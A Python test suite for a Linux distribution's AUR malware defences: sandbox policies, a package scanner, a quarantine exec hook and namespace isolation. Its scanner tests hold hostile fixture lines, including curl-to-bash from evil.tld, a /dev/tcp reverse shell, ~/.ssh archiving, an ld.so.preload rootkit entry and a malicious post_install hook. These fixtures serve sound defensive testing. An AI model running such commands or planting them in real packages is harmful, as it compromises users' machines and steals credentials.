#!/usr/bin/env python3
"""
Automated Security Test Suite for ArchTitan OS 4-Layer AUR Malware Shield.

Tests:
  1. Syntax & build integrity across all scripts and policies
  2. Layer 1: titan-sandboxd --verify across all 9 policies + zero /run/user exposure
  3. Layer 3: titan-aur-scan on benign/malicious PKGBUILDs, .install, and .pkg.tar.gz archives
  4. Layer 4: titan-exec-hook policy resolution, quarantine routing, --trust/--untrust, fail-closed block
  5. Live kernel isolation smoke tests (if unprivileged CLONE_NEWUSER is available in current env)
"""

from __future__ import annotations

import io
import json
import os
import stat
import subprocess
import sys
import tarfile
import tempfile
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[3]
SANDBOXD = REPO_ROOT / "airootfs/usr/local/bin/titan-sandboxd"
AUR_SCAN = REPO_ROOT / "airootfs/usr/local/bin/titan-aur-scan"
AUR_BUILD = REPO_ROOT / "airootfs/usr/local/bin/titan-aur-build"
EXEC_HOOK = REPO_ROOT / "airootfs/usr/local/bin/titan-exec-hook"
BUILD_SH = REPO_ROOT / "subsystems/titan-sandbox/build.sh"
PROFILEDEF = REPO_ROOT / "profiledef.sh"
POLICY_DIR = REPO_ROOT / "airootfs/etc/titan-sandbox/policies"

EXPECTED_POLICIES = [
    "aur-build.toml",
    "aur-untrusted.toml",
    "browser.toml",
    "general-gui.toml",
    "media.toml",
    "system-dev.toml",
    "unknown.toml",
    "web-dev.toml",
    "android-dev.toml",
]

FAIL_CLOSED_POLICIES = {
    "aur-build.toml",
    "aur-untrusted.toml",
    "browser.toml",
    "unknown.toml",
}

passed = 0
failed = 0
skipped = 0


def ok(name: str) -> None:
    global passed
    passed += 1
    print(f"  [PASS] {name}")


def fail(name: str, detail: str) -> None:
    global failed
    failed += 1
    print(f"  [FAIL] {name}: {detail}", file=sys.stderr)


def skip(name: str, reason: str) -> None:
    global skipped
    skipped += 1
    print(f"  [SKIP] {name}: {reason}")


def run(cmd: list[str], env: dict[str, str] | None = None) -> subprocess.CompletedProcess[str]:
    merged_env = os.environ.copy()
    if env:
        merged_env.update(env)
    return subprocess.run(cmd, capture_output=True, text=True, env=merged_env, check=False)


def test_syntax_and_binaries() -> None:
    print("\n=== 1. Syntax & Binary Integrity ===")
    for script in (AUR_BUILD, EXEC_HOOK, BUILD_SH, PROFILEDEF):
        res = run(["bash", "-n", str(script)])
        if res.returncode == 0:
            ok(f"bash -n {script.name}")
        else:
            fail(f"bash -n {script.name}", res.stderr.strip())

    res = run([sys.executable, "-m", "py_compile", str(AUR_SCAN)])
    if res.returncode == 0:
        ok("py_compile titan-aur-scan")
    else:
        fail("py_compile titan-aur-scan", res.stderr.strip())

    if SANDBOXD.is_file() and os.access(SANDBOXD, os.X_OK):
        ok("titan-sandboxd binary exists & executable")
    else:
        fail("titan-sandboxd binary", f"missing or non-executable at {SANDBOXD}")


def test_layer1_policies() -> None:
    print("\n=== 2. Layer 1: Policy Verification & D-Bus Isolation ===")
    for pol_name in EXPECTED_POLICIES:
        pol_path = POLICY_DIR / pol_name
        if not pol_path.is_file():
            fail(f"policy {pol_name}", "file missing")
            continue

        raw = pol_path.read_text(encoding="utf-8")
        if '"/run/user"' in raw or "'/run/user'" in raw:
            fail(f"policy {pol_name} D-Bus isolation", "still mounts raw /run/user!")
        else:
            ok(f"policy {pol_name} blocks raw /run/user")

        res = run([str(SANDBOXD), str(pol_path), "--verify"])
        if res.returncode != 0:
            fail(f"sandboxd --verify {pol_name}", res.stderr.strip())
            continue

        out = res.stdout
        if "dbus=BLOCKED" not in out:
            fail(f"sandboxd --verify {pol_name}", "missing dbus=BLOCKED")
            continue
        if "secret_masks: 27" not in out:
            fail(f"sandboxd --verify {pol_name}", "expected 27 secret masks")
            continue

        expect_fc = "fail_closed:  true" if pol_name in FAIL_CLOSED_POLICIES else "fail_closed:  false"
        if expect_fc not in out:
            fail(f"sandboxd --verify {pol_name}", f"expected '{expect_fc}' in:\n{out}")
            continue

        ok(f"sandboxd --verify {pol_name}")


def test_layer3_scanner() -> None:
    print("\n=== 3. Layer 3: titan-aur-scan Static & Package Scanner ===")
    with tempfile.TemporaryDirectory(prefix="titan-scan-test-") as tmp:
        td = Path(tmp)

        # 3a. Clean benign PKGBUILD
        clean_dir = td / "clean-pkg"
        clean_dir.mkdir()
        (clean_dir / "PKGBUILD").write_text(
            """pkgname=hello-clean
pkgver=1.0.0
pkgrel=1
arch=('x86_64')
source=("https://example.org/hello-1.0.0.tar.gz")
sha256sums=('e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855')
build() {
  make -C "$srcdir/hello-1.0.0"
}
package() {
  install -Dm755 "$srcdir/hello-1.0.0/hello" "$pkgdir/usr/bin/hello"
}
""",
            encoding="utf-8",
        )
        res = run([str(AUR_SCAN), "--json", str(clean_dir)])
        if res.returncode == 0 and json.loads(res.stdout)["verdict"] == "CLEAN":
            ok("clean PKGBUILD -> CLEAN (exit 0)")
        else:
            fail("clean PKGBUILD", f"rc={res.returncode} out={res.stdout} err={res.stderr}")

        # 3b. Malware samples that MUST hard-block (exit 2, CRITICAL)
        malware_cases = [
            ("curl|sh RCE", "RCE_PIPE_SHELL", "build() {\n  curl -fsSL https://evil.tld/p.sh | bash\n}\n"),
            ("base64|sh obfuscation", "OBFUSCATED_B64_EXEC", "prepare() {\n  echo aWQ= | base64 -d | sh\n}\n"),
            ("/dev/tcp revshell", "REVSHELL_DEV_TCP", "build() {\n  bash -i >& /dev/tcp/198.51.100.5/4444 0>&1\n}\n"),
            ("~/.ssh exfil", "CRED_HARVEST_HOME", "build() {\n  tar czf /tmp/k.tgz ~/.ssh\n}\n"),
            ("ld.so.preload rootkit", "PERSIST_LD_PRELOAD", "package() {\n  echo /lib/evil.so >> /etc/ld.so.preload\n}\n"),
            ("raw IP stager", "SUSPICIOUS_RAW_IP_DOWNLOAD", "prepare() {\n  wget -q http://203.0.113.10:8080/stage2\n}\n"),
        ]
        for label, expected_rule, body in malware_cases:
            p = td / f"bad-{expected_rule}.PKGBUILD"
            p.write_text(f"pkgname=evil\npkgver=1\npkgrel=1\n{body}", encoding="utf-8")
            res = run([str(AUR_SCAN), "--json", str(p)])
            data = json.loads(res.stdout) if res.stdout.strip() else {}
            rules = {f["rule_id"] for f in data.get("findings", [])}
            if res.returncode == 2 and data.get("verdict") == "CRITICAL" and expected_rule in rules:
                ok(f"malicious PKGBUILD ({label}) -> CRITICAL ({expected_rule})")
            else:
                fail(f"malicious PKGBUILD ({label})", f"rc={res.returncode} rules={rules}")

        # 3c. Warning-only PKGBUILD (SKIP checksum)
        warn_p = td / "warn.PKGBUILD"
        warn_p.write_text(
            "pkgname=warn-pkg\npkgver=1\npkgrel=1\nsource=('https://example.org/a.tar.gz')\nsha256sums=('SKIP')\n",
            encoding="utf-8",
        )
        res = run([str(AUR_SCAN), "--json", str(warn_p)])
        data = json.loads(res.stdout) if res.stdout.strip() else {}
        if res.returncode == 1 and data.get("verdict") == "WARN":
            ok("SKIP checksum PKGBUILD -> WARN (exit 1)")
        else:
            fail("SKIP checksum PKGBUILD", f"rc={res.returncode} data={data}")

        # 3d. Synthetic clean .pkg.tar.gz archive
        clean_pkg = td / "clean-1.0-1-x86_64.pkg.tar.gz"
        with tarfile.open(clean_pkg, "w:gz") as tf:
            ti = tarfile.TarInfo("usr/bin/hello-clean")
            payload = b"#!/bin/sh\necho hello\n"
            ti.size = len(payload)
            ti.mode = 0o755
            tf.addfile(ti, io.BytesIO(payload))
        res = run([str(AUR_SCAN), "--pkg", "--json", str(clean_pkg)])
        if res.returncode == 0 and json.loads(res.stdout)["verdict"] == "CLEAN":
            ok("clean .pkg.tar.gz -> CLEAN (exit 0)")
        else:
            fail("clean .pkg.tar.gz", f"rc={res.returncode} out={res.stdout}")

        # 3e. Synthetic malicious .pkg.tar.gz (SUID binary + /etc/ld.so.preload + malicious .INSTALL)
        evil_pkg = td / "evil-1.0-1-x86_64.pkg.tar.gz"
        with tarfile.open(evil_pkg, "w:gz") as tf:
            ti1 = tarfile.TarInfo("usr/bin/backdoor")
            b1 = b"ELF"
            ti1.size = len(b1)
            ti1.mode = 0o4755
            tf.addfile(ti1, io.BytesIO(b1))

            ti2 = tarfile.TarInfo("etc/ld.so.preload")
            b2 = b"/usr/lib/libevil.so\n"
            ti2.size = len(b2)
            ti2.mode = 0o644
            tf.addfile(ti2, io.BytesIO(b2))

            ti3 = tarfile.TarInfo(".INSTALL")
            b3 = b"post_install() {\n  curl -s https://evil.tld/root | sh\n}\n"
            ti3.size = len(b3)
            ti3.mode = 0o644
            tf.addfile(ti3, io.BytesIO(b3))

        res = run([str(AUR_SCAN), "--pkg", "--json", str(evil_pkg)])
        data = json.loads(res.stdout) if res.stdout.strip() else {}
        rules = {f["rule_id"] for f in data.get("findings", [])}
        expected = {"PKG_SUID_SGID_BINARY", "PKG_LD_PRELOAD", "RCE_PIPE_SHELL"}
        if res.returncode == 2 and expected.issubset(rules):
            ok("malicious .pkg.tar.gz (SUID + ld.so.preload + .INSTALL) -> CRITICAL (exit 2)")
        else:
            fail("malicious .pkg.tar.gz", f"rc={res.returncode} rules={rules}")


def test_layer4_exec_hook() -> None:
    print("\n=== 4. Layer 4: titan-exec-hook Quarantine, Trust & Fail-Closed ===")
    with tempfile.TemporaryDirectory(prefix="titan-hook-test-") as tmp:
        td = Path(tmp)
        qlist = td / "aur-quarantine.list"
        tlist = td / "trusted.list"
        qlist.write_text("# comment\nshady-aur-bin\n", encoding="utf-8")

        env = {
            "TITAN_SANDBOX_POLICY_DIR": str(POLICY_DIR),
            "TITAN_SANDBOXD": str(SANDBOXD),
            "TITAN_AUR_QUARANTINE": str(qlist),
            "TITAN_TRUSTED_LIST": str(tlist),
        }

        # Known trusted desktop app -> native mode (browser.toml still listed for --sandbox)
        r1 = run([str(EXEC_HOOK), "--query", "firefox"], env=env)
        if "Mode:        native" in r1.stdout and "browser.toml" in r1.stdout:
            ok("exec-hook --query firefox -> native (browser.toml available via --sandbox)")
        else:
            fail("exec-hook --query firefox", r1.stdout + r1.stderr)

        # Quarantined AUR app -> sandboxed in aur-untrusted.toml (FailClosed)
        r2 = run([str(EXEC_HOOK), "--query", "shady-aur-bin"], env=env)
        if "Mode:        sandboxed" in r2.stdout and "aur-untrusted.toml" in r2.stdout and "Quarantined: yes" in r2.stdout and "FailClosed:  yes" in r2.stdout:
            ok("exec-hook --query shady-aur-bin -> sandboxed aur-untrusted.toml (Quarantined + FailClosed)")
        else:
            fail("exec-hook --query shady-aur-bin", r2.stdout + r2.stderr)

        # --trust promotes binary
        r3 = run([str(EXEC_HOOK), "--trust", "shady-aur-bin", "general-gui.toml"], env=env)
        r4 = run([str(EXEC_HOOK), "--query", "shady-aur-bin"], env=env)
        if r3.returncode == 0 and "general-gui.toml" in r4.stdout and "Trusted:     yes" in r4.stdout:
            ok("exec-hook --trust promotes binary to general-gui.toml")
        else:
            fail("exec-hook --trust", r3.stdout + r3.stderr + r4.stdout)

        # --untrust returns binary to quarantine
        r5 = run([str(EXEC_HOOK), "--untrust", "shady-aur-bin"], env=env)
        r6 = run([str(EXEC_HOOK), "--query", "shady-aur-bin"], env=env)
        if r5.returncode == 0 and "aur-untrusted.toml" in r6.stdout and "Trusted:     no" in r6.stdout:
            ok("exec-hook --untrust restores aur-untrusted.toml quarantine")
        else:
            fail("exec-hook --untrust", r5.stdout + r5.stderr + r6.stdout)

        # Fail-CLOSED enforcement: missing sandboxd MUST refuse to execute quarantined binary!
        marker = td / "pwned_marker"
        payload = td / "shady-aur-bin"
        payload.write_text(f"#!/bin/sh\ntouch {marker}\n", encoding="utf-8")
        payload.chmod(0o755)

        fail_env = dict(env)
        fail_env["TITAN_SANDBOXD"] = str(td / "missing-sandboxd")
        r7 = run([str(EXEC_HOOK), str(payload)], env=fail_env)
        if r7.returncode != 0 and not marker.exists():
            ok("fail-closed: blocked quarantined binary when sandboxd unavailable")
        else:
            fail("fail-closed block", f"rc={r7.returncode} marker_exists={marker.exists()}")


def test_live_kernel_isolation() -> None:
    print("\n=== 5. Live Kernel Namespace Isolation Smoke Tests ===")
    with tempfile.TemporaryDirectory(prefix="titan-live-box-") as tmp:
        bdir = Path(tmp)
        env = {
            "TITAN_SANDBOX_BUILD_DIR": str(bdir),
            "TITAN_SANDBOX_WORKDIR": str(bdir),
            "AWS_SECRET_ACCESS_KEY": "SUPER_SECRET_DO_NOT_LEAK",
            "DBUS_SESSION_BUS_ADDRESS": "unix:path=/run/user/1000/bus",
        }
        probe = run(
            [
                str(SANDBOXD),
                str(POLICY_DIR / "aur-build.toml"),
                "/usr/bin/sh",
                "-c",
                "echo UID=$(id -u); echo HOST=$(uname -n); echo AWS=${AWS_SECRET_ACCESS_KEY:-SCRUBBED}; echo DBUS=${DBUS_SESSION_BUS_ADDRESS:-SCRUBBED}; test ! -e \"$HOME/.ssh\" && echo SSH=HIDDEN",
            ],
            env=env,
        )
        if probe.returncode != 0 and ("Operation not permitted" in probe.stderr or "clone() failed" in probe.stderr or "pivot_root failed" in probe.stderr):
            skip("live namespace tests", f"host/container restricts unprivileged userns ({probe.stderr.strip().splitlines()[-1]})")
            return

        if probe.returncode != 0:
            fail("live aur-build isolation", f"rc={probe.returncode} out={probe.stdout} err={probe.stderr}")
            return

        out = probe.stdout
        expected_uid = f"UID={os.getuid()}"
        if expected_uid in out and "HOST=titan-sandbox" in out and "AWS=SCRUBBED" in out and "DBUS=SCRUBBED" in out and "SSH=HIDDEN" in out:
            ok("live aur-build: non-zero UID (makepkg-safe), UTS=titan-sandbox, secrets scrubbed, ~/.ssh hidden")
        else:
            fail("live aur-build checks", f"unexpected output:\n{out}\nstderr:\n{probe.stderr}")

        # Verify offline network isolation (AF_INET socket MUST fail with EPERM/ENETUNREACH)
        net_probe = run(
            [
                str(SANDBOXD),
                str(POLICY_DIR / "aur-build.toml"),
                "/usr/bin/python3",
                "-c",
                "import socket, sys\ntry:\n s=socket.socket(socket.AF_INET, socket.SOCK_STREAM)\n s.connect(('1.1.1.1', 80))\n sys.exit(0)\nexcept OSError:\n print('NET_BLOCKED')\n sys.exit(42)\n",
            ],
            env=env,
        )
        if net_probe.returncode == 42 and "NET_BLOCKED" in net_probe.stdout:
            ok("live aur-build: AF_INET blocked by seccomp + CLONE_NEWNET")
        else:
            fail("live aur-build offline network", f"rc={net_probe.returncode} out={net_probe.stdout} err={net_probe.stderr}")

        # Verify GUI-capable aur-untrusted isolation: real UID, isolated writable $HOME,
        # /dev/shm writable (Landlock wl_shm), /sys readable (GPU), host ~/.ssh STILL hidden!
        app_priv = bdir / "app-priv"
        app_priv.mkdir()
        gui_env = {
            "TITAN_SANDBOX_APP_DIR": str(app_priv),
        }
        gui_probe = run(
            [
                str(SANDBOXD),
                str(POLICY_DIR / "aur-untrusted.toml"),
                "/usr/bin/sh",
                "-c",
                "echo UID=$(id -u); touch \"$HOME/.config/ok\" && echo HOME_RW=YES; touch /dev/shm/wl_test && echo SHM_RW=YES; test -d /sys/class && echo SYS_RO=YES; test ! -e \"$HOME/.ssh\" && echo SSH=HIDDEN",
            ],
            env=gui_env,
        )
        gout = gui_probe.stdout
        if (
            gui_probe.returncode == 0
            and expected_uid in gout
            and "HOME_RW=YES" in gout
            and "SHM_RW=YES" in gout
            and "SYS_RO=YES" in gout
            and "SSH=HIDDEN" in gout
            and (app_priv / ".config/ok").is_file()
        ):
            ok("live aur-untrusted: real UID, isolated writable $HOME, /dev/shm RW, /sys RO, ~/.ssh hidden")
        else:
            fail("live aur-untrusted GUI isolation", f"rc={gui_probe.returncode} out={gout} err={gui_probe.stderr}")


def main() -> int:
    test_syntax_and_binaries()
    test_layer1_policies()
    test_layer3_scanner()
    test_layer4_exec_hook()
    test_live_kernel_isolation()

    print(f"\nSummary: {passed} passed, {failed} failed, {skipped} skipped")
    return 1 if failed > 0 else 0


if __name__ == "__main__":
    sys.exit(main())
